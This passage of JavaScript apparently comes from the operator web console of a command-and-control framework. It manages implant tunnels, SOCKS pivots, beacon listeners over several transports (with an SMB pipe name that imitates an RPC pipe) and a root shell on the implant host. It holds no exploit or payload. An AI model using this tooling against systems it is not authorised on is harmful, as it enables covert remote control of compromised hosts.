    + (tunnelIsDropBox(row) ? tunnelCrown(true) : '')
    + '<b>' + esc(row.identity) + '</b>'
    + '<span class="pcard-pill' + (connected ? ' pcard-pill-ok' : '') + '">'
    + esc(row.state) + '</span>'
    + (row.hostname ? '<span>' + esc(row.hostname) + '</span>' : '')
    + (row.os ? '<span>' + esc(row.os) + '</span>' : '')
    + '</div>'
    + '<div class="pcard-two">'
    // Left: facts about the endpoint, then the SOCKS pivot.
    + '<div>'
    + '<div class="pcard-col-h">the endpoint</div>'
    + '<div class="pcard-kv">'
    + tunnelKv('peer', row.peer ? esc(row.peer) : '&mdash;')
    // The crypto path of both halves. A tunnel on the pure-Python cipher
    // moves roughly 50-200 KB/s, and an operator who cannot see that
    // spends the afternoon looking for a network fault that is not
    // there. Two values because they are two processes on two hosts and
    // either one bounds the throughput: `endpoint_crypto` comes from the
    // endpoint's own HELLO and is the one an `allow_slow_crypto` build is
    // about, `server_crypto` is this team server, which encrypts every
    // relayed byte as well.
    + tunnelKv('crypto', esc(String(row.endpoint_crypto || "unreported"))
         + (row.endpoint_crypto === "pure-python"
            ? ' &mdash; the endpoint is on pure-python AES-GCM, roughly '
              + '50-200 KB/s: a scan through this tunnel is slow because '
              + 'of the cipher, not the network'
            : ''))
    + tunnelKv('server', esc(String(row.server_crypto || "unknown"))
         + (row.server_crypto === "pure-python"
            ? ' &mdash; this team server is on pure-python AES-GCM, '
              + 'roughly 50-200 KB/s: it encrypts every relayed byte, so '
              + 'the tunnel is slow because of the cipher, not the network'
            : ''))
    + tunnelKv('in', esc(tunnelBytes(row.bytes_in)))
    + tunnelKv('out', esc(tunnelBytes(row.bytes_out)))
    + tunnelKv('fleet', row.linked ? 'agent ' + esc(row.agent) : 'unlinked')
    + '</div>'
    + '<div class="pcard-col-h" style="opacity:0.65;font-size:9px;'
    + 'margin:10px 0 4px 2px">socks</div>'
    + '<div class="pcard-port">127.0.0.1:' + esc(String(row.port))
    + '<small>' + esc(String(row.sessions)) + ' live session(s)'
    + (socks ? ' / ' + esc(String(socks.max_sessions)) : '') + '</small></div>'
    + (row.username
       ? '<div class="pcard-kv" style="margin-top:6px">'
         + tunnelKv('user', esc(row.username))
         + tunnelKv('pass', esc(row.password))
         + '</div>'
       : '')
    + (socks && socks.refused
       ? '<div class="pcard-hint">'
         + esc(String(socks.refused)) + ' refused on the SOCKS port'
         + (refused ? ' &mdash; ' + refused : '') + '</div>'
       : '')
    + (row.socks_detail
       ? '<div class="pcard-hint">' + esc(row.socks_detail) + '</div>'
       : '')
    + '</div>'
    // Right: the live session, or, with no port, the reason why --
    // under the same heading, so the column is never empty or silent.
    + '<div>'
    + '<div class="pcard-col-h">shell session</div>'
    + (row.shell
       ? tunnelShellBlock(row)
       : (row.shell_detail
          ? '<div class="pcard-hint">' + esc(row.shell_detail) + '</div>'
          : '<div class="pcard-hint">no shell port is open for this '
            + 'endpoint</div>'))
    + '</div>'
    + '</div>'
    // Why a tunnel refused to start. The endpoint child's stderr is
    // closed, so this sentence reaches an operator here or nowhere.
    + (row.refusal
       ? '<div class="pcard-warn" style="color:var(--red);'
         + 'border-left-color:var(--red);background:rgba(255,26,26,0.07)">'
         + esc(row.refusal) + '</div>'
       : '')
    + (row.detail
       ? '<div class="pcard-hint">' + esc(row.detail) + '</div>'
       : '')
    + '</div>';
}

function tunnelRenderDetail(){
  const box = document.getElementById("tc-detail");
  if(!box) return;
  const row = tunnelSelected ? tunnelRow(tunnelSelected) : null;
  if(!row){
    box.innerHTML = '<div class="lc-detail">An <strong>endpoint</strong> is '
      + 'one agent\'s tunnel, so starting or stopping one is a task that '
      + 'takes effect at that agent\'s next check-in, not now. Select a row '
      + 'for its SOCKS credential, its shell password and the commands to '
      + 'attach.</div>';
    return;
  }
  box.innerHTML = tunnelCard(row);
}

function tunnelRenderTools(){
  const srv = tunnelServerCache || {};
  const data = tunnelDataCache || {};
  const row = tunnelSelected ? tunnelRow(tunnelSelected) : null;
  const exists = !!srv.state && srv.state !== "unconfigured";
  const running = srv.state === "running";
  const can = !!data.managed;
  document.querySelectorAll("#tunnel-view .lc-tools button").forEach(btn => {
    const label = (btn.textContent || "").trim();
    if(label.indexOf("New") === 0){ btn.disabled = exists; return; }
    if(label === "Start"){ btn.disabled = !exists || !can || running; return; }
    if(label === "Stop"){ btn.disabled = !exists || !can || !running; return; }
    // Remove acts on the store, so it is offered only for the half the
    // console owns: a `c2.tunnel_server` block would come straight back
    // on the next start, and a control that appeared to remove it would
    // have lied about what it did.
    if(label === "Remove"){
      btn.disabled = !(data.stored && !running);
      return;
    }
    if(label === "Start endpoint"){
      btn.disabled = !(row && row.linked && !row.pending
                       && row.state !== "connected");
      return;
    }
    if(label === "Stop endpoint"){
      btn.disabled = !(row && row.linked && !row.pending
                       && row.state === "connected");
      return;
    }
  });
}

async function refreshTunnel(){
  if(!storedToken()) return;
  let data;
  try {
    data = await api("/api/server/tunnel");
  } catch(e) {
    const body = document.getElementById("tc-rows");
    if(body) body.innerHTML = '<tr><td colspan="8" class="lc-empty">'
      + esc(String(e.message || e)) + '</td></tr>';
    return;
  }
  tunnelDataCache = data;
  tunnelServerCache = data.server || {};
  if(tunnelServerCache.state === "running") tunnelDropped = 0;
  drawTunnelServer(tunnelServerCache, data.endpoints || [], data);
  drawTunnelRows(data.endpoints || []);
  tunnelDrawPill(tunnelServerCache, data.endpoints || [], data);
}

function showTunnelConsole(identity){
  const content = document.querySelector("#content");
  const view = document.getElementById("tunnel-view");
  if(!content || !view){
    console.warn("the page has no #tunnel-view, so there is nowhere to "
      + "draw the console");
    return;
  }
  // The other console first, because both hide `#content` and two views
  // shown at once would stack.
  const other = document.getElementById("listener-view");
  if(other) other.hidden = true;
  // Hidden, not emptied: those children are what `renderAgentView` wrote
  // and they are what comes back.
  content.style.display = "none";
  view.hidden = false;
  tunnelBindSortHeaders();
  if(identity) tunnelSelected = identity;
  startListenerPoll();
  refreshTunnel();
}

function hideTunnelConsole(){
  const content = document.querySelector("#content");
  const view = document.getElementById("tunnel-view");
  if(view) view.hidden = true;
  const other = document.getElementById("listener-view");
  if(other) other.hidden = true;
  if(content) content.style.display = "";
  startListenerPoll();
}

function tunnelConsoleOpen(){
  const view = document.getElementById("tunnel-view");
  return !!(view && !view.hidden);
}

// ── The two controls, and the latency each one has ──
//
// The server is one process and its button is immediate. An endpoint is
// one agent's tunnel, so its button queues a task that takes effect at
// that agent's next check-in. A stop that silently takes five minutes is
// the cousin of a start that silently does nothing, so each control says
// which kind it is.

async function tunnelAction(action){
  const srv = tunnelServerCache || {};
  if(!srv.state || srv.state === "unconfigured") return;
  // The connected ones, which is what the server counts for `dropped`
  // and what the sentence claims. Counting every row said "2 were
  // connected" about two endpoints that were already gone.
  const count = (tunnelRowsCache || [])
    .filter(r => r.state === "connected").length;
  // Asked before anything is sent: this is the one control here that
  // takes something away from every operator at once, and the number is
  // what makes the warning true for this deployment rather than general.
  if(action === "stop" && count && !confirm(
       "Stopping the tunnel server drops every endpoint at once: "
       + count + " connected now. Each one has to be tasked "
       + "'tunnel start' again, which takes effect at that agent's "
       + "next check-in. Stop it?")) return;
  try {
    const r = await fetch("/api/server/tunnel/" + action,
                          {method: "POST", headers: H()});
    const body = await r.json();
    if(!r.ok){
      toast("error", "Tunnel server " + action,
            esc(body.error || "refused"), 9000);
    } else {
      if(action === "stop") tunnelDropped = Number(body.dropped || 0);
      // "success" and not "ok": the toast styles are info, success,
      // warning and error, and an unknown tone falls back to the info
      // icon -- which is the wrong icon for "that worked".
      if(body.detail){
        toast("success", "Tunnel server " + action, esc(body.detail), 7000);
      }
    }
  } catch(e) {
    toast("error", "Tunnel server " + action,
          esc(String(e.message || e)), 8000);
  }
  await refreshTunnel();
}

async function tunnelEndpointAction(action){
  const row = tunnelSelected ? tunnelRow(tunnelSelected) : null;
  if(!row || !row.linked) return;
  try {
    const r = await fetch("/api/server/tunnel/endpoint/"
                          + encodeURIComponent(row.identity) + "/" + action,
                          {method: "POST", headers: H()});
    const body = await r.json();
    if(!r.ok){
      toast("error", "Endpoint " + action, esc(body.error || "refused"), 9000);
    } else if(body.detail){
      toast("success", "Endpoint " + action, esc(body.detail), 9000);
    }
  } catch(e) {
    toast("error", "Endpoint " + action, esc(String(e.message || e)), 8000);
  }
  await refreshTunnel();
}

function tunnelDrawPill(srv, rows, data){
  // One pill for one object. The listener pills answer "is anything
  // listening"; this answers the other half, because every endpoint
  // reaches this server through the tunnel server's port and goes down
  // with that process.
  const box = document.getElementById("tunnel-pill");
  if(!box) return;
  // Nothing configured is no light. A deployment with no tunnel server
  // has nothing to be up or down, and a grey dot for it would be a
  // thing to check at 3am that can never change.
  if(!srv || !srv.state || srv.state === "unconfigured"){
    box.innerHTML = "";
    return;
  }
  const health = listenerHealth(srv);
  const count = (rows || []).length;
  const bits = ["tunnel server on " + (srv.bind_host || "?") + ":"
                + (srv.bind_port || "?")];
  if(srv.detail) bits.push(srv.detail);
  if(data && data.boot_failure) bits.push(data.boot_failure);
  bits.push(count + " endpoint" + (count === 1 ? "" : "s"));
  box.innerHTML = '<span class="lc-pill" title="' + esc(bits.join(" — ")) + '"'
    + ' id="tunnel-pill-button">'
    + '<span class="lc-dot ' + health.tone + '"></span>'
    + ico("plug") + ' :' + esc(String(srv.bind_port || "?"))
    + ' &middot; ' + esc(String(count)) + ' endpoint'
    + (count === 1 ? '' : 's') + '</span>';
  const button = document.getElementById("tunnel-pill-button");
  if(button){
    button.addEventListener("click", () => { showTunnelConsole(); });
  }
}

async function tunnelRemove(){
  const data = tunnelDataCache || {};
  if(!data.stored) return;
  if(!confirm("Remove this tunnel server? It is taken out of this "
      + "server's inventory and will not come back on the next start. "
      + "The Noise key and the port table under the data directory are "
      + "left alone.")) return;
  try {
    const r = await fetch("/api/server/tunnel",
                          {method: "DELETE", headers: H()});
    const body = await r.json();
    if(!r.ok) toast("error", "Remove", esc(body.error || "refused"), 9000);
    else tunnelSelected = null;
  } catch(e) {
    toast("error", "Remove", esc(String(e.message || e)), 8000);
  }
  await refreshTunnel();
}

// ── New tunnel server ──
//
// One field outside the fold, because one is what a tunnel server cannot
// be guessed without: the port its endpoints dial. Everything else has a
// defensible default -- the loopback SOCKS range, the keepalive, the bind
// host -- and is inside it.
//
// What is not here is the shell port range. A shell port is a root shell
// on the implant host; its absence is the switch, and this form says so
// and names the two settings and the file they go in. An input that
// cannot work is worse than none, and this one would open that port.

async function showTunnelNew(){
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target === overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel lc-new tc-new";
  panel.style.minWidth = "420px";
  panel.style.maxWidth = "540px";
  panel.innerHTML = '<h2>' + ico("plug") + ' New tunnel server</h2>'
    + '<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">' + ico("close") + '</button>'
    + '<p style="font-size:11px;color:var(--text2);margin:0 0 10px">'
    + 'Checked by the same validator the next start uses, so what this '
    + 'accepts the next start accepts. Kept in this server\'s data '
    + 'directory, not in raccoon.yaml, and it comes back serving after a '
    + 'restart. There is one tunnel server per deployment.</p>'
    + '<label>Bind port <input id="tc-new-port" type="number" min="1" max="65535" value="8446"></label>'
    + '<details>'
    + '<summary>More</summary>'
    + '<label>Bind host <input id="tc-new-host" value="0.0.0.0"></label>'
    + '<div class="lc-two">'
    + '<label>SOCKS first <input id="tc-new-socks-first" type="number" min="1" max="65535" value="19050"></label>'
    + '<label>SOCKS last <input id="tc-new-socks-last" type="number" min="1" max="65535" value="19099"></label>'
    + '</div>'
    + '<p class="lc-note">One SOCKS port per endpoint, on this server\'s '
    + 'loopback. The range bounds how many endpoints can be served at '
    + 'once.</p>'
    + '<label>Keepalive seconds <input id="tc-new-keepalive" type="number" min="1" value="30"></label>'
    + '</details>'
    // Always visible, inside the fold or out of it: the one setting this
    // form deliberately does not offer, and where it goes instead.
    + '<p class="lc-note">No shell port is opened. A shell port is a '
    + '<strong>root shell on the implant host</strong>, so it is switched '
    + 'on by writing <code>shell_port_first</code> and '
    + '<code>shell_port_last</code> into the <code>c2.tunnel_server</code> '
    + 'block of <code>raccoon.yaml</code> and restarting the team server. '
    + 'This form will not write it.</p>'
    + '<div id="tc-new-refusal"></div>'
    + '<div class="lc-actions">'
    + '<button type="button" class="lc-primary" onclick="tunnelCreate(true)">Create and start</button>'
    + '<button type="button" onclick="tunnelCreate(false)">Create</button>'
    + '</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
  const port = document.getElementById("tc-new-port");
  if(port) port.focus();
}

async function tunnelCreate(startIt){
  const panel = document.querySelector(".tc-new");
  if(!panel) return;
  const refusal = document.getElementById("tc-new-refusal");
  const buttons = panel.querySelectorAll(".lc-actions button");
  const value = id => {
    const el = document.getElementById(id);
    return el ? String(el.value || "").trim() : "";
  };
  refusal.innerHTML = "";
  buttons.forEach(b => { b.disabled = true; });
  try {
    const r = await fetch("/api/server/tunnel", {
      method: "POST",
      headers: Object.assign({"Content-Type": "application/json"}, H()),
      body: JSON.stringify({
        bind_host: value("tc-new-host") || "0.0.0.0",
        bind_port: Number(value("tc-new-port")),
        socks_port_first: Number(value("tc-new-socks-first")),
        socks_port_last: Number(value("tc-new-socks-last")),
        keepalive_seconds: Number(value("tc-new-keepalive")),
        start: !!startIt,
      }),
    });
    const body = await r.json();
    if(!r.ok){
      // The validator's own sentence, unchanged. A second opinion
      // written here would be a second validator, and two drift.
      refusal.innerHTML = '<p class="lc-refusal">'
        + esc(body.error || "refused") + '</p>';
      return;
    }
    if(body.start_refused){
      // Created, not started, and both facts said: an operator who has
      // to free a port should not also have to describe the server
      // again, and the block is already saved.
      toast("warning", "Created, not started", esc(body.start_refused),
            10000);
    } else {
      toast("success", "Tunnel server created",
            esc(value("tc-new-host") + ":" + value("tc-new-port")), 5000);
    }
    panel.closest(".loot-overlay").remove();
    await refreshTunnel();
  } catch(e) {
    refusal.innerHTML = '<p class="lc-refusal">'
      + esc(String(e.message || e)) + '</p>';
  } finally {
    buttons.forEach(b => { b.disabled = false; });
  }
}

// ── The header's pills, and the one poll that feeds them ──
//
// The pills are the only part of this console an operator sees without
// opening it. Past a few listeners the row would push the header's icon
// buttons off a narrow window, so it collapses to one summary pill.
const PILL_LIMIT = 4;
let listenerPollTimer = null;
let listenerCountdownTimer = null;
let listenerAgentsCache = [];

function listenerPillTitle(row){
  // The word behind the colour, one hover away: counters, uptime and the
  // reason the row is in the state it is in.
  const counters = Object.keys(row.counters || {})
    .map(k => k.replace(/_/g, " ") + " " + row.counters[k]).join(" · ");
  const bits = [row.transport + " on "
    + (row.identity ? "implant " + row.identity
       : row.bind_host + ":" + row.bind_port)];
  if(row.detail) bits.push(row.detail);
  if(counters) bits.push(counters);
  return bits.join(" — ");
}

function listenerDrawPills(rows){
  const box = document.getElementById("listener-pills");
  if(!box) return;
  // The built-in row gets no pill: it is up for as long as this page is
  // loaded at all, so a light for it could never go out.
  const real = (rows || []).filter(row => !row.builtin);
  if(!real.length){ box.innerHTML = ""; return; }
  if(real.length > PILL_LIMIT){
    const serving = real.filter(r => r.state === "running").length;
    const worst = real.some(r => r.state === "died") ? "down"
      : serving < real.length ? "quiet" : "up";
    box.innerHTML = '<span class="lc-pill" title="'
      + esc(real.map(listenerPillTitle).join(" | ")) + '"'
      + ' onclick="showListenerConsole()">'
      + '<span class="lc-dot ' + worst + '"></span>'
      + serving + '/' + real.length + ' listeners</span>';
    return;
  }
  box.innerHTML = real.map(row => {
    const health = listenerHealth(row);
    const where = row.identity ? esc(String(row.identity))
      : ":" + esc(String(row.bind_port));
    return '<span class="lc-pill" title="' + esc(listenerPillTitle(row)) + '"'
      + ' data-listener-pill="' + esc(String(row.name)) + '">'
      + '<span class="lc-dot ' + health.tone + '"></span>'
      + esc(String(row.transport)) + ' ' + where + '</span>';
  }).join("");
  box.querySelectorAll("[data-listener-pill]").forEach(pill => {
    pill.addEventListener("click", () => {
      showListenerConsole(pill.getAttribute("data-listener-pill"));
    });
  });
}

function nextCheckIn(agents, now){
  // When the next agent is due, from what the server already records:
  // `last_seen` and the interval the beacon reported. The server computes
  // the same thing for the tunnel panel (`_tunnel_expected`); this is the
  // fleet's soonest.
  //
  // An agent already overdue gets 0 seconds and `overdue`, never a
  // negative number: the question this answers is "is it worth waiting",
  // and "it was due four minutes ago" is what the agent's own row says.
  let soonest = null;     // the next one still to come
  let late = 0;           // how many are already past due
  (agents || []).forEach(agent => {
    const seen = Date.parse(agent.last_seen);
    const interval = Number(agent.interval || 300);
    if(!seen || !interval) return;
    const left = Math.round((seen + interval * 1000 - now) / 1000);
    if(left <= 0){ late++; return; }
    if(soonest === null || left < soonest) soonest = left;
  });
  // The soonest **upcoming** one, and not simply the smallest number.
  // Taking the minimum over everything made one overdue agent hold the
  // header at "overdue" for as long as it stayed dead, which is most of
  // the time an agent is dead -- so the one figure an operator reads to
  // decide whether to wait said nothing about the four agents that were
  // about to check in. Found on 2026-12-02 by looking at the figure.
  if(soonest === null && !late) return null;
  if(soonest === null) return {seconds: 0, overdue: true, late: late};
  return {seconds: soonest, overdue: false, late: late};
}

function listenerDrawCountdown(){
  // The selected agent's uptime rides this tick rather than starting a
  // second one-second timer: both want the same rate, and two intervals
  // for one rate is two things to stop.
  agentTickUptime();
  const box = document.getElementById("listener-due");
  if(!box) return;
  const due = nextCheckIn(listenerAgentsCache, Date.now());
  if(!due){ box.innerHTML = ""; return; }
  const clock = Math.floor(due.seconds / 60) + ":"
    + String(due.seconds % 60).padStart(2, "0");
  // An overdue agent is said beside the countdown rather than instead of
  // it: both facts matter, and one of them hid the other.
  const text = due.overdue ? "all overdue" : clock;
  const title = due.overdue
    ? "Every agent is past its expected check-in"
    : "The next expected check-in, from each agent's own interval"
      + (due.late ? " \u2014 " + due.late + " agent"
                    + (due.late === 1 ? " is" : "s are") + " overdue" : "");
  box.innerHTML = '<span class="lc-pill '
    + (due.overdue || due.late ? "overdue" : "due")
    + '" title="' + esc(title) + '">' + ico("refresh") + ' ' + esc(text)
    + (due.late && !due.overdue ? ' <span class="oc-late">+'
        + due.late + ' late</span>' : '')
    + '</span>';
}

function startListenerPoll(){
  // One timer for the header and both consoles. A second one would ask
  // every child's control socket twice as often, and `status()` makes
  // that call under its supervisor's lock -- on both sides, because the
  // tunnel supervisor and the listener supervisor were built on the same
  // `listeners/child.py`.
  if(listenerPollTimer){ clearInterval(listenerPollTimer); listenerPollTimer = null; }
  if(document.hidden) return;
  const open = listenerConsoleOpen() || tunnelConsoleOpen();
  const every = open ? 2000 : 5000;
  listenerPollTimer = setInterval(() => {
    refreshListeners();
    refreshTunnel();
  }, every);
  const label = document.getElementById("lc-auto");
  if(label) label.textContent = "refreshing every " + (every / 1000) + "s";
  const tunnelLabel = document.getElementById("tc-auto");
  if(tunnelLabel){
    tunnelLabel.textContent = "refreshing every " + (every / 1000) + "s";
  }
  if(!listenerCountdownTimer){
    // The countdown ticks in the page between polls: a second's accuracy
    // from a request every two seconds would be a request per second.
    listenerCountdownTimer = setInterval(listenerDrawCountdown, 1000);
  }
}

function stopListenerPoll(){
  if(listenerPollTimer){ clearInterval(listenerPollTimer); listenerPollTimer = null; }
}

document.addEventListener("visibilitychange", () => {
  if(document.hidden){
    stopListenerPoll();
  } else {
    startListenerPoll();
    refreshListeners();
    // Both, because both were left as the tab was hidden. A console
    // coming back to a state from before the tab lost focus is the stale
    // panel this round removed from the tunnel.
    refreshTunnel();
  }
});

function listenerProposedName(transport, port){
  // What an operator would have typed. Recomputed while either field
  // changes, until they edit the name themselves.
  const clean = String(transport || "").replace(/[^a-z0-9]/gi, "");
  const digits = String(port || "").replace(/[^0-9]/g, "");
  return digits ? clean + "-" + digits : clean;
}

async function showListenerNew(){
  const cfg = await api("/api/server/config");
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target === overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel lc-new";
  panel.style.minWidth = "420px";
  panel.style.maxWidth = "540px";
  // Two fields outside the fold and everything else inside it, because
  // "quick" is the requirement: a transport and a port are what a
  // listener cannot be guessed without.
  panel.innerHTML = '<h2>' + ico("antenna") + ' New listener</h2>'
    + '<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">' + ico("close") + '</button>'
    + '<p style="font-size:11px;color:var(--text2);margin:0 0 10px">'
    + 'Checked by the same validator the next start uses, so what this '
    + 'accepts the next start accepts. Kept in this server\'s data '
    + 'directory, not in raccoon.yaml.</p>'
    + '<div class="lc-two">'
    + '<label>Transport <select id="lc-new-transport" onchange="listenerNewChanged()">'
    + '<option value="https" selected>https</option>'
    + '<option value="smb">smb</option>'
    + '<option value="quic">quic</option>'
    + '<option value="dns">dns</option>'
    + '</select></label>'
    + '<label>Port <input id="lc-new-port" type="number" min="1" max="65535" value="8444" oninput="listenerNewChanged()"></label>'
    + '</div>'
    + '<label>Name <input id="lc-new-name" oninput="this.dataset.edited=\'1\'"></label>'
    + '<details>'
    + '<summary>More</summary>'
    + '<label>Bind host <input id="lc-new-host" value="0.0.0.0"></label>'
    + '<label>Relay URL <input id="lc-new-relay" readonly></label>'
    + '<p class="lc-note" id="lc-new-relay-note" style="display:none"></p>'
    + '<label>TLS <select id="lc-new-tls" onchange="listenerNewChanged()">'
    + '<option value="none" selected>none — something in front terminates it</option>'
    + '<option value="generate">generate a self-signed pair here</option>'
    + '<option value="files">certificate files I name</option>'
    + '</select></label>'
    + '<div id="lc-new-tls-files" style="display:none">'
    + '<label>Certificate file <input id="lc-new-cert" placeholder="/etc/raccoon/listener.pem"></label>'
    + '<label>Key file <input id="lc-new-key" placeholder="/etc/raccoon/listener.key"></label>'
    + '</div>'
    + '<label id="lc-new-zone-label" style="display:none">DNS zone <input id="lc-new-zone" placeholder="c2.example.com"></label>'
    + '<label id="lc-new-pipe-label" style="display:none">SMB pipe name <input id="lc-new-pipe" value="msrpc_6e2f"></label>'
    + '<label>Max body bytes <input id="lc-new-cap" placeholder="16777216"></label>'
    + '</details>'
    + '<div id="lc-new-refusal"></div>'
    + '<div class="lc-actions">'
    + '<button type="button" class="lc-primary" onclick="listenerCreate(true)">Create and start</button>'
    + '<button type="button" onclick="listenerCreate(false)">Create</button>'
    + '</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
  // The relay URL is computed and never asked: it is this server's own
  // beacon socket, and an operator typing it is an operator who can get
  // it wrong in a way whose only symptom is a beacon that never checks
  // in. `cfg.ssl` decides the scheme -- and on an --ssl server the note
  // below says the one thing this form cannot fix.
  panel.dataset.scheme = cfg.ssl ? "https" : "http";
  panel.dataset.host = cfg.host && cfg.host !== "0.0.0.0" ? cfg.host : "127.0.0.1";
  panel.dataset.port = String(cfg.port);
  panel.dataset.ssl = cfg.ssl ? "1" : "";
  listenerNewChanged();
}

function listenerNewRelayUrl(){
  const panel = document.querySelector(".lc-new");
  if(!panel) return "";
  const transport = (document.getElementById("lc-new-transport") || {}).value;
  const root = panel.dataset.scheme + "://" + panel.dataset.host + ":"
    + panel.dataset.port;
  return transport === "dns" ? root : root + "/api/v1/beacon";
}

function listenerNewChanged(){
  const panel = document.querySelector(".lc-new");
  if(!panel) return;
  const transport = document.getElementById("lc-new-transport").value;
  const port = document.getElementById("lc-new-port").value;
  const name = document.getElementById("lc-new-name");
  if(name && !name.dataset.edited){
    name.value = listenerProposedName(transport, port);
  }
  const relay = document.getElementById("lc-new-relay");
  if(relay) relay.value = listenerNewRelayUrl();
  const note = document.getElementById("lc-new-relay-note");
  if(note){
    if(panel.dataset.ssl){
      // `relay()` uses urllib's default context, which verifies the
      // chain. With --ssl and a self-signed certificate every relay
      // fails, and the only symptom is a beacon that never checks in.
      // True of a hand-written listener in raccoon.yaml today too; the
      // console's job is to stop it being a surprise.
      note.style.display = "";
      note.textContent = "This server serves TLS, and a listener verifies "
        + "the certificate chain when it relays. A self-signed server "
        + "certificate makes every relay fail: use a certificate the host "
        + "trusts, or point the relay URL at something that terminates "
        + "TLS properly.";
    } else {
      note.style.display = "none";
    }
  }
  const tls = (document.getElementById("lc-new-tls") || {}).value;
  const files = document.getElementById("lc-new-tls-files");
  if(files) files.style.display = tls === "files" ? "" : "none";
  const zone = document.getElementById("lc-new-zone-label");
  if(zone) zone.style.display = transport === "dns" ? "" : "none";
  const pipe = document.getElementById("lc-new-pipe-label");
  if(pipe) pipe.style.display = transport === "smb" ? "" : "none";
}

async function listenerCreate(startIt){
  const panel = document.querySelector(".lc-new");
  if(!panel) return;
  const refusal = document.getElementById("lc-new-refusal");
  const buttons = panel.querySelectorAll(".lc-actions button");
  const value = id => {
    const el = document.getElementById(id);
    return el ? String(el.value || "").trim() : "";
  };
  const transport = value("lc-new-transport");
  const settings = {};
  if(transport === "dns" && value("lc-new-zone")) settings.zone = value("lc-new-zone");
  if(transport === "smb" && value("lc-new-pipe")) settings.pipe_name = value("lc-new-pipe");
  if(value("lc-new-cap")) settings.max_body_bytes = value("lc-new-cap");
  const tls = value("lc-new-tls");
  refusal.innerHTML = "";
  buttons.forEach(b => { b.disabled = true; });
  try {
    if(tls === "generate"){
      const made = await fetch("/api/server/listeners/certificate",
        {method: "POST", headers: H()});
      const paths = await made.json();
      if(!made.ok) throw new Error(paths.error || "a certificate could not be made");
      settings.cert_file = paths.cert_file;
      settings.key_file = paths.key_file;
    } else if(tls === "files"){
      if(value("lc-new-cert")) settings.cert_file = value("lc-new-cert");
      if(value("lc-new-key")) settings.key_file = value("lc-new-key");
    }
    const r = await fetch("/api/server/listeners", {
      method: "POST",
      headers: Object.assign({"Content-Type": "application/json"}, H()),
      body: JSON.stringify({
        name: value("lc-new-name"),
        transport: transport,
        bind_host: value("lc-new-host") || "0.0.0.0",
        bind_port: Number(value("lc-new-port")),
        settings: settings,
        start: !!startIt,
      }),
    });
    const body = await r.json();
    if(!r.ok){
      // The validator's own sentence, unchanged. A second opinion written
      // here would be a second validator, and two drift.
      refusal.innerHTML = '<p class="lc-refusal">' + esc(body.error || "refused") + '</p>';
      return;
    }
    if(body.start_refused){
      toast("warning", "Created, not started", esc(body.start_refused), 10000);
    } else {
      toast("success", "Listener created", esc(value("lc-new-name")), 5000);
    }
    panel.closest(".loot-overlay").remove();
    listenerSelected = value("lc-new-name");
    await refreshListeners();
  } catch(e) {
    refusal.innerHTML = '<p class="lc-refusal">' + esc(String(e.message || e)) + '</p>';
  } finally {
    buttons.forEach(b => { b.disabled = false; });
  }
}

// ── The operator shell ──
//
// One terminal, onto the operator's own hardware implant. The channel it
// rides is raised and dropped with beacon tasks that only take effect at
// the implant's next check-in, so opening and closing are both requests
// with a delay -- and this view's whole job is to say which of the four
// states it is in without overstating any of them.

let opshellSession = null;
let opshellTerm = null;
let opshellTimer = null;
let opshellAttached = false;
let opshellAbort = null;
let opshellStarted = 0;
let opshellLast = null;
let opshellKeys = "";
let opshellFlushing = false;
let opshellTrouble = "";
let opshellNoted = "";
// What the terminal should be told when the last measurement fell back to
// the default -- the reason and what follows from it -- or "" when it fitted.
// Set by `opshellMeasure`, read once by `opshellAttach` to say so in the
// terminal: the size is fixed for the connection, so an operator who finds a
// small terminal in a wide box has no other way to learn why.
let opshellUnfitted = "";
// Whether the card is parked in the sidebar rather than shown. Hidden and
// not taken down: see `opshellMinimise`.
let opshellMinimised = false;
// The last state `opshellPoll` read. The parked label is drawn from it --
// by `opshellMinimise`, and by `opshellEndSession` when a session ends
// under a parked card -- so the label is the truth from the moment it
// appears, and a remnant still names the device its session ran on. It is
// not cleared when a session ends, for that reason: what it is, always, is
// the last thing this view was told.
let opshellSeen = null;
// The markup this page last wrote into the dock, and what the poll decides
// against. Not `dock.innerHTML`: a browser's getter re-serializes the DOM,
// so a remnant's `&#10005;` reads back as `✕` and an `&#39;` in a hostname
// reads back as `'` -- measured in a browser at offsets 474 and 293 -- and
// a guard comparing the two would find them different on every single
// tick, rewriting the dock every two seconds and destroying the buttons in
// it, which is the defect the guard exists to prevent. Nothing else in the
// page writes the dock, so this is the node's content. Every write to the
// dock sets it, and both places the dock is removed clear it. What the
// clearing holds is no dock and no remembered markup, so that a later
// conditional park cannot skip its first write; today the park writes
// unconditionally, so a stale value would not be drawn empty -- the
// resets keep the invariant and nothing observable depends on them yet.
let opshellDockHtml = "";
// `state.target` as the render that drew the list now in the page had it.
// The put-back in `opshellPoll` has to tell an operator's pick from the
// markup's own preselection, and reading the list cannot: both are just a
// value. This is the one difference between them -- a value that is still
// what the last render selected was put there by that render, not by
// anyone -- so the put-back is made conditional on it. Without it a tab
// nobody had touched held the designation it had been drawn with on every
// tick, while the strip beside the list, which is drawn fresh, named the
// one another tab had since made: one view naming two devices, with Open
// acting on the list.
//
// Written only beside the write it describes, so a tick whose redraw was
// suppressed leaves it naming what is still in the page. `""` and not
// null, because that is what the list's value is when the placeholder is
// the selected option, and the two are compared.
let opshellDrawnTarget = "";
// Where this tab remembers the session it is holding, so a reload can put
// the card back instead of leaving a live root shell on the device with
// nothing on screen. `sessionStorage` and not `localStorage`: it is per
// tab and it dies with the tab, which is the lifetime of a claim this page
// holds. Anything else the card has to remember across a reload belongs
// beside it under this key's own prefix, and is cleared with it in
// `opshellRemember` -- with one exception, `_gone`, which is written by
// the very path that clears the id and has to outlive it: it is the
// sentence saying why the card did not come back, and `showOperatorShell`
// clears it when it says it.
let opshellStore = "raccoon_opshell_session";
// Set by `opshellResume`, read once by `opshellAttach`. A resumed card is
// a **new** shell: the bridge's TCP connection is the shell, so the stream
// going away with the old page killed the pty. Measured across a reload:
// pid 75 to 78, the working directory back to / from /etc, and a variable
// that had been set gone. A terminal that comes back looking like the one
